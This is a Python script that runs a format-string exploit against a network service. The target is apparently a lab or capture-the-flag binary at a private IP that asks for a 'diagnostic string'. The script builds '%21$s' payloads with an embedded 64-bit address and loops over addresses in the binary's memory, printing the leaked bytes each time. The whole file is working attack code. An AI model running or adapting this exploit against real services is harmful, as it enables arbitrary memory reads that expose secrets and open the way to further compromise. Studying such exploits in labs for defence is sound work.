#!/usr/bin/env python3
import socket
import struct
import re

HOST = "172.31.102.101"
PORT = 10134
ARG = 21
ADDR_OFF = (ARG - 6) * 8


def p64(x):
    return struct.pack("<Q", x)


def make_payload(addr: int, spec: bytes = b"%21$s") -> bytes:
    # Put target address exactly at arg21, offset 120 from start of buffer.
    if len(spec) > ADDR_OFF:
        raise ValueError("spec too long")
    return spec + b"A" * (ADDR_OFF - len(spec)) + p64(addr)


def query(addr: int) -> bytes:
    payload = make_payload(addr)
    with socket.create_connection((HOST, PORT), timeout=5) as s:
        s.settimeout(2)
        data = b""
        while b"Enter diagnostic string:" not in data:
            try:
                c = s.recv(4096)
            except socket.timeout:
                break
            if not c:
                break
            data += c
        s.sendall(payload + b"\n")
        data = b""
        while b"Enter model name:" not in data:
            try:
                c = s.recv(4096)
            except socket.timeout:
                break
            if not c:
                break
            data += c
        return data


def extract(data: bytes) -> bytes:
    tag = b"Diagnostic output: "
    start = data.find(tag)
    if start < 0:
        return data
    start += len(tag)
    end = data.find(b"\n\nEnter model name:", start)
    if end < 0:
        end = len(data)
    # strip filler A's after the %s result
    body = data[start:end]
    idx = body.find(b"AAAA")
    if idx >= 0:
        body = body[:idx]
    return body


def main():
    addrs = [
        0x400000, 0x401000, 0x4011d0, 0x4011f5, 0x4013f8, 0x401525,
        0x402000, 0x402020, 0x402040, 0x402080, 0x402100, 0x402200,
        0x403e00, 0x404000, 0x404080, 0x404100, 0x404200,
    ]
    for a in addrs:
        print("=" * 80)
        print(hex(a))
        try:
            raw = query(a)
            leak = extract(raw)
            print(repr(leak[:300]))
            try:
                print(leak[:300].decode(errors="replace"))
            except Exception:
                pass
        except Exception as e:
            print(f"ERROR {type(e).__name__}: {e}")


if __name__ == "__main__":
    main()
